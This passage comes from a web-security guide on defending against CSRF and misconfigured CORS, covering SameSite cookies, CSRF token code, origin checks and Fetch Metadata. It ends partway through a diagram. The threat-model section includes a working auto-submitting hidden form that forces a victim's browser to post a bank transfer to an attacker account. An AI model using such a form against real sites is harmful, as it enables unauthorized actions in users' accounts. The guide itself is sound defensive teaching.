---
title: CSRF and CORS Defense for Modern Web Applications
description: "Threat models, specification mechanics, and defense-in-depth implementation for CSRF and CORS — SameSite cookies (RFC 10025), CSRF tokens, origin verification, Fetch Metadata, and CORS preflight, with the misconfigurations attackers actually exploit."
date: 2026-02-26
lastVerified: 2027-01-02
tags: [security, "web-security", authentication]
---
# CSRF and CORS Defense for Modern Web Applications

CSRF and CORS sit on opposite sides of the same problem: how the browser
manages cross-origin trust on behalf of an already-authenticated user. CSRF
exploits *ambient authority* — the browser attaches your cookies to a request
the user did not intend. CORS is the controlled relaxation of the
[same-origin policy](https://developer.mozilla.org/en-US/docs/Web/Security/Same-origin_policy)
so the *response* can be read by JavaScript on a different origin. Conflating
the two is one of the most consistent ways production code breaks: CORS is
not a CSRF defense, and SameSite is not a CORS substitute.

This article covers the spec-level mechanics of both, the defense layers a
modern stack should adopt together, and the misconfigurations that turn either
into a foot-gun. The target reader is a senior engineer who needs to design or
audit cookie attributes, CSRF tokens, and CORS headers for a production SPA +
JSON API.

```mermaid
%% Diagram: CSRF / CORS Defense Surface
%% Type: flowchart
%%{init: {'htmlLabels': false}}%%
flowchart TB
    subgraph AS["Attack Surface"]
        direction TB
        CSRF["CSRF<br/>Ambient authority"]
        XSOrigin["Cross-Origin Reads<br/>Violate SOP"]
    end

    subgraph BD["Browser Defenses"]
        direction TB
        SOP["Same-Origin Policy<br/>Default isolation"]
        SameSite["SameSite Cookies<br/>Cookie scoping"]
        FetchMeta["Fetch Metadata<br/>Sec-Fetch-*"]
        CORS["CORS Protocol<br/>Controlled relaxation"]
    end

    subgraph SD["Server Defenses"]
        direction TB
        Tokens["CSRF Tokens<br/>Synchronizer /<br/>Double-Submit"]
        OriginCheck["Origin Allowlist<br/>Origin / Referer"]
        CustomHeaders["Custom Headers<br/>X-CSRF-Token"]
    end

    CSRF --> SameSite
    CSRF --> Tokens
    CSRF --> OriginCheck
    CSRF --> CustomHeaders
    XSOrigin --> SOP
    XSOrigin --> CORS
    CSRF --> FetchMeta
```

*Browser-side defenses (SameSite, Fetch Metadata, CORS) and server-side defenses (CSRF tokens, origin verification, custom headers) compose to block CSRF and police cross-origin reads.*

## Mental model

- **Same-Origin Policy (SOP)** is the browser's default. Scripts on `A` cannot read responses, DOM, or storage belonging to `B` when `A` and `B` differ in scheme, host, or port[^sop].
- **CSRF** abuses ambient authority. Cookies for `bank.com` are attached to *any* request to `bank.com` regardless of which page initiated it, so an attacker page can trigger writes the user never approved.
- **CORS** is *not* a security boundary. It does not prevent requests from being sent. It governs whether JavaScript on the initiating origin is allowed to *read the response*. A well-configured server still receives the request — and if that request can mutate state, you also need a CSRF defense.
- **`Sec-Fetch-*` headers** give the server the request's context (was it a navigation? a same-origin XHR? an `<img>`?), letting you reject obviously hostile shapes before any token check.

Defense in depth is non-negotiable: each individual control has a documented bypass. The combination is what holds.

| Defense | What it protects | Documented bypass |
| --- | --- | --- |
| `SameSite=Strict` | Cross-site cookie attachment for all methods | Same-site XSS, subdomain takeover, embedded same-site frames |
| `SameSite=Lax` | Cross-site cookie attachment for non-safe methods (POST/PUT/DELETE/PATCH) | Top-level GET navigations; `Lax-allowing-unsafe` window for default-Lax cookies under 2 minutes old[^lau] |
| Synchronizer / signed double-submit token | Cross-site state-changing requests | XSS that can read the token off the page |
| CORS allowlist | Cross-origin **reads** of authenticated responses | Misconfigured wildcards, reflected `Origin`, trusted `null` |
| Custom request header (e.g. `X-CSRF-Token`) | Cross-origin AJAX writes (forces a preflight); forms cannot send it at all | A CORS policy that lets the attacker's origin send the header; XSS |
| `Origin` / `Referer` allowlist | Most cross-site requests where these are present | Requests where both headers are absent (privacy mode, downgrades) |
| `Sec-Fetch-Site` filtering | Cross-site fetches to sensitive endpoints in modern browsers | Legacy browsers without Fetch Metadata |

[^sop]: [MDN — Same-origin policy](https://developer.mozilla.org/en-US/docs/Web/Security/Same-origin_policy). Origin = (scheme, host, port).
[^lau]: [RFC 10025 §5.6.7.2](https://www.rfc-editor.org/rfc/rfc10025.html#section-5.6.7.2) defines `Lax-allowing-unsafe` as an enforcement *mode* (not a `SameSite` value) that user agents *may* apply to default-`Lax` cookies for top-level navigations using unsafe HTTP methods, with the recommended cookie-age cap of 2 minutes.

## The CSRF threat model

CSRF (Cross-Site Request Forgery) tricks an authenticated user's browser into
making a state-changing request to a target origin. The attacker does not need
to read the response; they only need the request to *fire* with the user's
cookies attached.

### Attack mechanics

The attack requires three preconditions, all of which the user-agent provides
by default:

1. The user is authenticated to the target with a session cookie that the browser will attach automatically.
2. The target authorizes the action based on that cookie alone (no per-request token, no origin check).
3. The attacker can induce the user's browser to issue the request — via `<img>`, `<form>`, `fetch()`, `<link rel="prefetch">`, or any other element that initiates a network request.

```mermaid
%% Diagram: CSRF Attack Flow
%% Type: sequence
%%{init: {'htmlLabels': false}}%%
sequenceDiagram
    participant User as User Browser
    participant Attacker as attacker.com
    participant Target as bank.com

    User->>Target: Login (establishes session cookie)
    Target-->>User: Set-Cookie session=abc123 (no SameSite attribute)

    User->>Attacker: Visit malicious page
    Attacker-->>User: HTML with hidden auto-submit form

    Note over User: Top-level POST may attach<br/>session cookie under Lax-allowing-unsafe<br/>(cookie age <= 2 minutes)

    User->>Target: POST /transfer (to=attacker, amount=10000)
    Target-->>User: 200 OK (cookie validated, transfer recorded)
```

*CSRF attack flow: the attacker page causes the victim's browser to issue an authenticated POST to the target, which cannot distinguish it from a real user action.*

The browser sees a request to `bank.com` and attaches `bank.com`'s cookies as
it always does. The server has nothing in the request that distinguishes the
attacker-induced POST from a deliberate one — both carry the same valid
session cookie.

### Attack vectors

| Vector | Method | Requires user action | Notes |
| --- | --- | --- | --- |
| `<img src="...">` | GET | None | Will run on every page view |
| `<form method="POST">` auto-submit | POST | None | The classic vector |
| `<form>` to `_blank` | POST | Click | Enabled by anchor-target tricks |
| `fetch()` / `XMLHttpRequest` with credentials | Any | None | Response unreadable, but the request still fires |
| `<link rel="prefetch">`, speculation rules | GET | None | Often forgotten in prefetch threat-modeling[^prefetch] |
| Service Worker `fetch()` | Any | None | Within scope of an attacker-controlled origin only |

**Example — hidden auto-submitted form:**

```html title="attacker.com/index.html"
<form action="https://bank.com/transfer" method="POST" id="evil">
  <input type="hidden" name="to" value="attacker-account" />
  <input type="hidden" name="amount" value="10000" />
</form>
<script>
  document.getElementById("evil").submit()
</script>
```

[^prefetch]: [Speculation Rules API — security considerations](https://developer.chrome.com/docs/web-platform/prerender-pages#privacy_considerations) (Chrome). Prerendered pages execute scripts and may issue subrequests.

### What CSRF cannot do

- **Read responses.** Same-origin policy blocks JavaScript on the attacker page from reading the response body[^sop]. CSRF is write-only by construction.
- **Forge requests with custom headers without preflight.** Setting any non-CORS-safelisted header (e.g. `X-CSRF-Token`, `Authorization`, or any custom name) forces an OPTIONS preflight that the target server can refuse[^fetch-simple].
- **Bypass `SameSite=Strict`.** Strict cookies are not attached on cross-site requests at all.
- **Extract CSRF tokens from rendered pages.** That requires XSS — a different and stronger vulnerability.

[^fetch-simple]: [Fetch Standard — CORS-safelisted request-header](https://fetch.spec.whatwg.org/#cors-safelisted-request-header). Anything else triggers preflight.

## SameSite cookies

`SameSite` is the primary CSRF defense because it operates at the user agent,
before the request is built. Its semantics are normatively defined in
[RFC 10025 §5.6.7](https://www.rfc-editor.org/rfc/rfc10025.html#section-5.6.7),
the December 2026 cookie specification that obsoletes RFC 6265.

### Enforcement modes

| Mode | Behavior | Use case |
| --- | --- | --- |
| `Strict` | Cookie sent only when the request's site matches the cookie's site | Session and auth cookies |
| `Lax` | Same-site requests + cross-site **top-level navigations** that use a *safe* HTTP method (GET, HEAD) | Default; balances security and usability |
| `None` | Sent in all contexts. **Requires `Secure`** — browsers reject `SameSite=None` without it[^samesite-none] | Cross-site embeds, third-party SDKs, federated login that round-trips through another origin |

In the spec, a missing or unrecognised `SameSite` value gets the `Default`
enforcement, which behaves like `Lax` apart from the optional exception
described below.

[^samesite-none]: [web.dev — SameSite cookies explained](https://web.dev/articles/samesite-cookies-explained); [Chromium intent-to-ship](https://groups.google.com/a/chromium.org/g/blink-dev/c/AknSSyQTGYs/m/YKBxPCScCwAJ).

#### "Same-site" vs "same-origin"

These are not the same. Two requests are *same-site* when the [registrable
domain](https://html.spec.whatwg.org/multipage/browsers.html#concept-origin)
matches (eTLD+1 per the [Public Suffix List](https://publicsuffix.org/)).
Two requests are *same-origin* when scheme, host, and port all match.

- `https://app.example.com` ↔ `https://api.example.com` → **same-site**, cross-origin
- `https://example.com` ↔ `https://example.co.uk` → cross-site (different registrable domains)
- `http://example.com` ↔ `https://example.com` → cross-site under [Schemeful Same-Site](https://web.dev/articles/schemeful-samesite)

This matters for `__Host-` cookies and for SameSite enforcement: a subdomain
takeover on `abandoned.example.com` is still *same-site* with `app.example.com`.

### Default behaviour across browsers

[Chrome 80](https://www.chromium.org/updates/same-site/) (February 2020, rolled
back during the early pandemic and resumed in July with Chrome 84) was the first
mainstream browser to treat cookies without an explicit `SameSite` attribute
as `Lax`. Edge followed from version 86. Firefox and Safari do not apply that
default.

> [!IMPORTANT]
> Always set `SameSite` *explicitly*. Relying on browser defaults gives you
> different behavior across vendors and versions, and forfeits the strongest
> control you have over cross-site cookie attachment.

```http
Set-Cookie: __Host-session=abc123; Secure; HttpOnly; SameSite=Strict; Path=/
```

### `Lax-allowing-unsafe` (the "Lax+POST" exception)

When Chrome shipped Lax-by-default, it broke SSO flows that relied on
cross-site `POST` callbacks (SAML, some OAuth modes). The mitigation
codified in
[RFC 10025 §5.6.7.2](https://www.rfc-editor.org/rfc/rfc10025.html#section-5.6.7.2)
is the `Lax-allowing-unsafe` enforcement mode:

- It is *not* a `SameSite` value you set on a cookie.
- It is an enforcement mode the user agent **MAY** apply to cookies that
  *did not* explicitly specify a `SameSite` attribute.
- When active, those cookies are attached to top-level cross-site navigations
  using unsafe methods (e.g. `POST`) provided the cookie age is at most
  2 minutes (the spec's recommended ceiling).

> [!WARNING]
> The exception only applies to cookies *without* a `SameSite` attribute. Any
> cookie that sets `SameSite=Strict`, `Lax`, or `None` is never eligible. The
> mitigation is a transitional crutch: Chromium described it as temporary
> ([SameSite Updates, Nov 2019](https://www.chromium.org/updates/same-site/))
> and recommends migrating SSO flows to `SameSite=None; Secure`.

### Cookie prefixes: `__Host-` and `__Secure-`

Cookie name prefixes
([RFC 10025 §4.1.3](https://www.rfc-editor.org/rfc/rfc10025.html#section-4.1.3))
let the server pin security properties through the cookie name itself. The
browser refuses to set a cookie that violates the prefix's invariants, so the
guarantees survive misconfigured proxies, CDNs, and frameworks.

| Prefix | Browser-enforced invariants |
| --- | --- |
| `__Secure-` | Must be `Secure`; can only be set over HTTPS |
| `__Host-` | Must be `Secure`; **must not** have a `Domain` attribute (locked to the exact host); must have `Path=/`; cannot be set over HTTP |
| `__Http-` | Must be `Secure` and `HttpOnly`, which proves it was set by a `Set-Cookie` header and not by script |
| `__Host-Http-` | The `__Host-` and `__Http-` rules combined |

`__Host-` is the strictest: it makes the cookie un-overwriteable by sibling
subdomains. If `app.example.com` issues `__Host-session`, an attacker who
takes over `evil.example.com` cannot displace it; without the prefix, a
sibling subdomain could write a `Domain=example.com` cookie that shadows or
replaces the legitimate one[^host-prefix]. The two `Http` prefixes are newer and
not part of RFC 10025. They come from the IETF's
[layered cookies draft](https://datatracker.ietf.org/doc/draft-ietf-httpbis-layered-cookies/);
Chrome and Firefox enforce them, Safari does not yet, so treat them as extra
hardening.

```http
Set-Cookie: __Host-session=abc123; Secure; HttpOnly; Path=/; SameSite=Strict
```

The trade-off: `__Host-` cookies cannot be shared across subdomains. If your
auth domain (`auth.example.com`) needs to issue cookies that the application
domain (`app.example.com`) reads, use `__Secure-` and a `Domain=example.com`
attribute, accepting the sibling-subdomain risk in exchange.

[^host-prefix]: [OWASP CSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html).

### Picking a SameSite mode

```mermaid
%% Diagram: SameSite Mode Decision
%% Type: flowchart
%%{init: {'htmlLabels': false}}%%
flowchart TB
    Start["Setting an authentication<br/>or session cookie"]
    Q1{"Embedded cross-site<br/>(iframes, third-party SDK,<br/>cross-site POST SSO)?"}
    Q2{"Cross-site top-level<br/>navigation must keep<br/>the user logged in?"}
    Q3{"Cookie scoped to<br/>a single host with<br/>no subdomain sharing?"}

    None["SameSite=None; Secure<br/>+ CSRF token MANDATORY<br/>+ explicit Origin allowlist"]
    Lax["SameSite=Lax; Secure; HttpOnly<br/>+ CSRF token for state-changing<br/>POST/PUT/DELETE/PATCH"]
    Strict["SameSite=Strict; Secure; HttpOnly<br/>+ __Secure- prefix; Domain=example.com<br/>+ CSRF token (defense in depth)"]
    StrictHost["SameSite=Strict; __Host-<br/>+ CSRF token<br/>(strongest default)"]

    Start --> Q1
    Q1 -- "Yes" --> None
    Q1 -- "No" --> Q2
    Q2 -- "Yes" --> Lax
    Q2 -- "No" --> Q3
    Q3 -- "Yes" --> StrictHost
    Q3 -- "No, must share across subdomains" --> Strict
```

*Decision tree for SameSite cookie mode based on cross-site embed and subdomain sharing requirements; defense-in-depth additions are listed alongside each choice.*

### SameSite behavior matrix

The exact "is the cookie sent?" answer depends on three things: the cookie's `SameSite` mode, the request's site relationship to the cookie's site, and — for cross-site requests — whether it is a top-level navigation and its HTTP method.

| Request shape                                                    | `Strict` | `Lax`                          | `None; Secure`   |
| ---------------------------------------------------------------- | -------- | ------------------------------ | ---------------- |
| Same-site (any method, any context)                              | sent     | sent                           | sent             |
| Cross-site top-level navigation, safe method (GET / HEAD)        | not sent | sent                           | sent             |
| Cross-site top-level navigation, unsafe method (POST / PUT / …)  | not sent | not sent[^lau-matrix]          | sent             |
| Cross-site sub-resource (`<img>`, `<script>`, `<iframe>`, fetch) | not sent | not sent                       | sent             |
| Cross-scheme (HTTP ↔ HTTPS) of the same registrable domain       | not sent | not sent (Schemeful Same-Site) | sent to `https` only |

[^lau-matrix]: Default-`Lax` cookies (no explicit `SameSite` attribute) are subject to the `Lax-allowing-unsafe` exception above; cookies that explicitly set `SameSite=Lax` are not eligible.

The `None` column is what the cookie rules allow. A browser's third-party cookie blocking or partitioning can still withhold the cookie.

### Partitioned cookies (CHIPS)

[Cookies Having Independent Partitioned State (CHIPS)](https://privacysandbox.google.com/cookies/chips) adds a `Partitioned` attribute that double-keys the cookie on *(top-level site, cookie host)* instead of just the cookie host. A widget embedded on `news.example` and the same widget embedded on `shop.example` see separate cookie jars even though both talk to the same widget host. Shipped in Chromium 114; reached the cross-engine "newly available" baseline in December 2025[^chips-mdn].

| Without `Partitioned`                                                    | With `Partitioned`                                                                       |
| ------------------------------------------------------------------------ | ---------------------------------------------------------------------------------------- |
| One global cookie jar per cookie host across all top-level sites         | One cookie jar per *(top-level site, cookie host)* pair                                  |
| Safari and Firefox block or partition third-party cookies by default; Chrome still allows them | The portable way for embedded widgets (chat, payments) to keep their own state |
| `__Host-` + `Secure` recommended                                         | Must include `Secure` and `SameSite=None`; `__Host-` prefix recommended[^chips-mdn]      |

```http
Set-Cookie: __Host-widget=abc123; Secure; Path=/; SameSite=None; Partitioned
```

CHIPS is a *cross-site state* control, not a CSRF defense. A request from `news.example` to the embedded widget on `widget.example` is still cross-site, so partitioned cookies tagged `SameSite=None` are still attached to attacker-induced requests inside that same partition. Pair them with the same CSRF token + `Origin` allowlist + Fetch Metadata stack you would use for any other `SameSite=None` cookie.

[^chips-mdn]: [MDN — Cookies Having Independent Partitioned State (CHIPS)](https://developer.mozilla.org/en-US/docs/Web/Privacy/Guides/Privacy_sandbox/Partitioned_cookies). The `Partitioned` attribute requires `Secure` and is intended for cookies set with `SameSite=None`.

### What SameSite does not protect against

1. **Same-site XSS.** A script running on any subdomain shares the SameSite cookie scope. SameSite does nothing against attacks already inside the trust boundary.
2. **Subdomain takeover.** An abandoned `*.example.com` host that an attacker can register or DNS-hijack is *same-site* with everything else under `example.com`.
3. **Same-site GET state changes.** If `GET /transfer?to=evil` mutates state, `SameSite=Lax` will happily attach the cookie on a top-level navigation. (Don't do that — but the SameSite layer is not what saves you.)
4. **Speculation / prerender / prefetch.** User-initiated speculative loads can carry credentials in some browsers; this is a moving target[^prefetch].

The takeaway: SameSite is necessary, never sufficient. Always pair it with a
server-side defense for state-changing endpoints.

## CSRF tokens

CSRF tokens add per-request authentication beyond the ambient cookie. The
server embeds a secret value in the rendered page (or sets it as a non-HTTP
cookie), and validates that the value comes back with each state-changing
request. The attacker's page cannot read the token cross-origin, so cannot
include the right value in a forged request.

### Synchronizer token pattern (stateful)

The server generates a random token, stashes it in the user's session
record, and embeds it in forms or returns it in a JSON bootstrap.

```javascript title="csrf-synchronizer.ts"
import crypto from "crypto"

class SynchronizerTokenManager {
  generateToken(session) {
    const token = crypto.randomBytes(32).toString("hex")
    session.csrfToken = token
    return token
  }

  verifyToken(session, submittedToken) {
    if (!session.csrfToken || typeof submittedToken !== "string") return false
    const expected = Buffer.from(session.csrfToken)
    const submitted = Buffer.from(submittedToken)
    if (expected.length !== submitted.length) return false
    return crypto.timingSafeEqual(expected, submitted)
  }
}

app.use((req, res, next) => {
  if (!req.session.csrfToken) {
    req.session.csrfToken = crypto.randomBytes(32).toString("hex")
  }
  res.locals.csrfToken = req.session.csrfToken
  next()
})
```

Use [`crypto.timingSafeEqual`](https://nodejs.org/api/crypto.html#cryptotimingsafeequala-b)
to defeat timing oracles on the comparison. Compare the byte lengths first:
`timingSafeEqual` throws `RangeError` when the buffers differ in length,
which otherwise turns a junk token into an unhandled error.

| Advantage | Disadvantage |
| --- | --- |
| Strongest guarantee — token is server-state | Requires session storage on every authenticated request |
| Easy to reason about and audit | Hostile to stateless / serverless deployments |
| Built-in to virtually every framework | Session storage scales with active users |

### Signed double-submit cookie (stateless)

Recommended by [OWASP](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html#signed-double-submit-cookie-recommended)
when you cannot keep server-side state. The server sets a CSRF cookie and
requires the same value in a header or body field. The trick is the *signing*:
the token is bound to the session via HMAC so an attacker who can write a
cookie cannot simply set both sides to a value of their choice.

OWASP's recommended construction:

```text
message = sessionID.length + "!" + sessionID + "!" + randomValue.length + "!" + randomValue
hmac    = HMAC_SHA256(serverSecret, message)
token   = hex(hmac) + "." + hex(randomValue)
```

The length-prefix delimiters defend against ambiguity attacks where an
attacker who controls part of the input could rearrange components to produce
a colliding HMAC.

```javascript title="csrf-signed-double-submit.ts"
import crypto from "crypto"

class SignedDoubleSubmitCSRF {
  constructor(secretKey) {
    this.secretKey = secretKey
  }

  generateToken(sessionId) {
    const rand = crypto.randomBytes(16).toString("hex")
    const message = `${sessionId.length}!${sessionId}!${rand.length}!${rand}`
    const hmac = crypto
      .createHmac("sha256", this.secretKey)
      .update(message)
      .digest("hex")
    return `${hmac}.${rand}`
  }

  verifyToken(sessionId, token) {
    if (typeof token !== "string" || !token.includes(".")) return false
    const [submittedHmac, rand] = token.split(".")
    const message = `${sessionId.length}!${sessionId}!${rand.length}!${rand}`
    const expected = crypto
      .createHmac("sha256", this.secretKey)
      .update(message)
      .digest("hex")
    const submitted = Buffer.from(submittedHmac)
    if (submitted.length !== expected.length) return false
    return crypto.timingSafeEqual(submitted, Buffer.from(expected))
  }
}

const csrf = new SignedDoubleSubmitCSRF(process.env.CSRF_SECRET)

app.post("/api/transfer", (req, res) => {
  const cookieToken = req.cookies["__Host-csrf"]
  const headerToken = req.headers["x-csrf-token"]

  if (
    !cookieToken ||
    cookieToken !== headerToken ||
    !csrf.verifyToken(req.session.id, headerToken)
  ) {
    return res.status(403).json({ error: "CSRF validation failed" })
  }
  // process request
})
```

> [!WARNING]
> Give the CSRF cookie the `__Host-` prefix and `SameSite=Strict`. The HMAC
> binding is what rejects a planted cookie, but without `__Host-` an attacker
> who controls a subdomain can still set a `Domain=example.com` cookie that
> shadows yours, and with an unsigned or unbound token that defeats the whole
> pattern.

```mermaid
%% Diagram: Signed Double-Submit CSRF Token Flow
%% Type: sequence
%%{init: {'htmlLabels': false}}%%
sequenceDiagram
    participant Browser
    participant Server

    Note over Server: secret = HMAC key (server-only)
    Browser->>Server: GET /app (authenticated session)
    Note over Server: rand = randomBytes(16)<br/>token = HMAC(secret, sessionID + rand) + "." + rand
    Server-->>Browser: 200 OK<br/>Set-Cookie __Host-csrf=token Secure HttpOnly SameSite=Strict Path=/<br/>HTML embeds same token in form or meta tag

    Note over Browser: User submits the form, or JS reads token<br/>from meta and sets X-CSRF-Token header

    Browser->>Server: POST /transfer<br/>Cookie __Host-csrf=token<br/>X-CSRF-Token token<br/>Body ...

    Note over Server: 1. cookie == header<br/>2. split header into hmac and rand<br/>3. recompute HMAC(secret, sessionID + rand)<br/>4. constant-time compare with submitted hmac
    alt Both checks pass
        Server-->>Browser: 200 OK
    else Mismatch or tamper
        Server-->>Browser: 403 Forbidden + log security event
    end
```

*Signed double-submit token lifecycle: server signs (sessionID, rand) with HMAC, sets it in a __Host- cookie, and requires the same value in the header on each state-changing request.*

### Custom request header

The simplest server-side CSRF defense for AJAX is to require a custom request
header on state-changing methods. Any header outside the
[CORS-safelisted set](https://fetch.spec.whatwg.org/#cors-safelisted-request-header)
forces a CORS preflight, which the cross-origin attacker page cannot
satisfy without the server's explicit `Access-Control-Allow-Headers`.

```javascript title="custom-header-middleware.ts"
function requireCustomHeader(req, res, next) {
  if (["POST", "PUT", "DELETE", "PATCH"].includes(req.method)) {
    if (req.headers["x-requested-with"] !== "XMLHttpRequest") {
      return res.status(403).json({ error: "Missing CSRF header" })
    }
  }
  next()
}

await fetch("/api/transfer", {
  method: "POST",
  headers: {
    "Content-Type": "application/json",
    "X-Requested-With": "XMLHttpRequest",
  },
  credentials: "include",
  body: JSON.stringify({ amount: 100 }),
})
```

This works because `application/json` is *also* not in the safelisted
content-type list[^fetch-simple], so even without the custom header the
request would preflight. Two failure modes to watch for:

- **HTML form submissions** are simple requests by design and cannot set
  custom headers. The middleware above therefore rejects every form post,
  your own included; endpoints that accept forms need a token instead.
- **Service workers and proxies** sometimes strip `X-Requested-With`. Don't
  rely on a single header existing; combine with a real CSRF token.

| Framework convention | Header name |
| --- | --- |
| Rails | `X-CSRF-Token` |
| Laravel | `X-CSRF-TOKEN`, `X-XSRF-TOKEN` |
| Django | `X-CSRFToken` |
| Angular, axios | `X-XSRF-TOKEN` |
| Express with `csrf-csrf` | `x-csrf-token` |

### Origin / Referer verification

`Origin` and `Referer` are [forbidden request-header names](https://fetch.spec.whatwg.org/#forbidden-request-header) in the Fetch standard — JavaScript cannot set or override them. That makes them trustworthy *when present*. The `Origin` header itself is defined by [RFC 6454](https://datatracker.ietf.org/doc/html/rfc6454) as the (scheme, host, port) tuple of the request initiator, or the literal string `null` for opaque origins. The catch is when they are absent: privacy
modes, `Referrer-Policy: no-referrer`, certain `<meta>` policies, and
intra-origin tooling can strip both.

| Header | Sent on | Notes |
| --- | --- | --- |
| `Origin` | CORS requests, and any request whose method is not `GET` or `HEAD` | Always exactly the (scheme, host, port) tuple or the literal string `null` |
| `Referer` | Most navigations and subresource requests | Subject to `Referrer-Policy`; the page can downgrade or strip |

```javascript title="origin-verification-middleware.ts"
const ALLOWED_ORIGINS = new Set([
  "https://app.example.com",
  "https://www.example.com",
])

function verifyOrigin(req, res, next) {
  const origin = req.headers["origin"]
  const referer = req.headers["referer"]

  let sourceOrigin = origin || null
  if (!sourceOrigin && referer) {
    try {
      sourceOrigin = new URL(referer).origin
    } catch {
      sourceOrigin = null
    }
  }

  if (sourceOrigin === "null") {
    return res.status(403).json({ error: "Null origin not allowed" })
  }

  if (sourceOrigin && !ALLOWED_ORIGINS.has(sourceOrigin)) {
    return res.status(403).json({ error: "Origin not allowed" })
  }

  if (!sourceOrigin && !["GET", "HEAD", "OPTIONS"].includes(req.method)) {
    return res.status(403).json({ error: "Missing origin/referer" })
  }
  next()
}
```

Reject requests where both headers are absent on state-changing methods —
that case should fall back to a token, not "trust by silence". Treat the
literal string `"null"` as hostile, never as "missing".

## Fetch Metadata: server-side request filtering

[Fetch Metadata Request Headers](https://www.w3.org/TR/fetch-metadata/) (a W3C
Working Draft) attach `Sec-Fetch-*` headers to requests sent over HTTPS, telling the server what kind of fetch it is *before* the
server has to inspect cookies, paths, or bodies. The
[`Sec-` prefix is forbidden](https://fetch.spec.whatwg.org/#forbidden-request-header)
to JavaScript, so attackers cannot spoof the request shape.

### Header values

**`Sec-Fetch-Site`** — relationship between the request initiator and the target:

| Value | Meaning |
| --- | --- |
| `same-origin` | Same scheme, host, port |
| `same-site` | Same registrable domain, different origin |
| `cross-site` | Different registrable domain |
| `none` | User-initiated (address bar, bookmark, restored tab) |

**`Sec-Fetch-Mode`** — request mode:

| Value | Meaning |
| --- | --- |
| `navigate` | Top-level navigation |
| `cors` | CORS mode, the `fetch()` default even for same-origin URLs |
| `no-cors` | Embeds such as `<img>` and classic `<script>` |
| `same-origin` | Request explicitly made in same-origin mode |
| `websocket` | WebSocket upgrade |

**`Sec-Fetch-Dest`** — destination context (e.g. `document`, `iframe`,
`script`, `image`, `style`, `font`, `empty` for `fetch()` / `XHR`,
`audio`, `video`, `worker`, `serviceworker`).

**`Sec-Fetch-User`** — `?1` if the navigation was activated by a user gesture
(click, keyboard); omitted otherwise.

### Resource Isolation Policy

A typical guard rejects cross-site requests by default, then opens up the
cases you actually want: people following links to your site and assets meant
to be embedded elsewhere.

```javascript title="fetch-metadata-policy.ts"
const PUBLIC_EMBEDS = new Set(["image", "script", "style"])

function fetchMetadataPolicy(req, res, next) {
  res.vary(["Sec-Fetch-Site", "Sec-Fetch-Mode", "Sec-Fetch-Dest"])

  const site = req.headers["sec-fetch-site"]
  const mode = req.headers["sec-fetch-mode"]
  const dest = req.headers["sec-fetch-dest"]

  if (!site) return next() // no Fetch Metadata: rely on the other layers
  if (site !== "cross-site") return next() // same-origin, same-site, none

  // Inbound links and redirects
  const isNavigation = mode === "navigate" && req.method === "GET"
  if (isNavigation && dest !== "object" && dest !== "embed") return next()

  // Assets that are meant to be embedded elsewhere
  if (req.method === "GET" && PUBLIC_EMBEDS.has(dest) && req.path.startsWith("/public/")) {
    return next()
  }

  return res.status(403).json({ error: "Cross-site request blocked" })
}
```

This follows the Resource Isolation Policy in
[web.dev: Protect your resources from web attacks with Fetch Metadata](https://web.dev/articles/fetch-metadata).
Add an exception for any path that serves a cross-site CORS API, and reject
`same-site` too if you do not trust every subdomain.

### Browser support

First supporting versions, per
[MDN](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Sec-Fetch-Site):

| Header | Chrome | Edge | Firefox | Safari |
| --- | --- | --- | --- | --- |
| `Sec-Fetch-Site` | 76 | 79 | 90 | 16.4 |
| `Sec-Fetch-Mode` | 76 | 79 | 90 | 16.4 |
| `Sec-Fetch-Dest` | 80 | 80 | 90 | 16.4 |
| `Sec-Fetch-User` | 76 | 79 | 90 | Not supported |

Treat Fetch Metadata as a defense-in-depth layer, not the sole defense:
older browsers and a small share of clients send no `Sec-Fetch-*` headers
at all. Reject hostile shapes, but always fall through to your token check
when the headers are missing.

## CORS: controlled SOP relaxation

[CORS](https://fetch.spec.whatwg.org/#http-cors-protocol) is a browser
mechanism that lets a server declare which foreign origins are allowed to
*read* its responses. It does not authenticate the request, it does not stop
the request from being sent, and it does not police what the server does with
the request — it only changes what JavaScript on the initiating origin can
observe in the response.

### Same-Origin Policy refresher

Two URLs share an origin when scheme, host, and port all match. SOP blocks:

- JavaScript reading cross-origin response bodies and headers (other than a small CORS-safelisted set)
- Reading cross-origin DOM, `localStorage`, `sessionStorage`, IndexedDB
- Direct cross-origin cookie access from JavaScript

It does **not** block:

- Sending cross-origin requests (`<img>`, `<form>`, `fetch` with `mode: 'no-cors'`)
- Embedding cross-origin resources (`<img>`, `<script>`, `<link>`, `<iframe>`)
- Cross-origin form submissions

That last point is the entire reason CSRF is its own problem: SOP intentionally allows the request, just not the read.

### Simple vs. preflighted requests

A request is "simple" — no preflight required — when **all** of the following
hold ([Fetch Standard](https://fetch.spec.whatwg.org/#cors-safelisted-request-header)):

1. Method is `GET`, `HEAD`, or `POST`.
2. Apart from headers the browser adds itself, only safelisted ones are set (`Accept`, `Accept-Language`, `Content-Language`, `Content-Type` with restrictions, `Range`).
3. If `Content-Type` is set, its value is one of `application/x-www-form-urlencoded`, `multipart/form-data`, or `text/plain`.
4. No `ReadableStream` in the request body.
5. No upload event listeners on `XMLHttpRequest.upload` (no upload progress event listeners).
6. No safelisted header value exceeds 128 bytes, and together they total at most 1024 bytes[^safelist-bytes].

Anything else triggers an `OPTIONS` preflight. The implication for security
design: defaulting to JSON request bodies (`Content-Type: application/json`)
or any custom header automatically forces a preflight, giving the server a
chance to reject before the real request runs.

[^safelist-bytes]: [Fetch Standard — CORS-safelisted request-header](https://fetch.spec.whatwg.org/#cors-safelisted-request-header), per-header 128-byte cap and 1024-byte aggregate cap.

```http title="Preflight request"
OPTIONS /api/data HTTP/1.1
Host: api.example.com
Origin: https://app.example.com
Access-Control-Request-Method: POST
Access-Control-Request-Headers: content-type, x-csrf-token
```

```http title="Preflight response"
HTTP/1.1 204 No Content
Access-Control-Allow-Origin: https://app.example.com
Access-Control-Allow-Methods: POST, GET, OPTIONS
Access-Control-Allow-Headers: Content-Type, X-CSRF-Token
Access-Control-Allow-Credentials: true
Access-Control-Max-Age: 7200
Vary: Origin
```

```mermaid
%% Diagram: CORS Preflight + Actual Request
%% Type: sequence
%%{init: {'htmlLabels': false}}%%
sequenceDiagram
    participant Page as app.example.com (page)
    participant UA as Browser
    participant API as api.example.com (server)

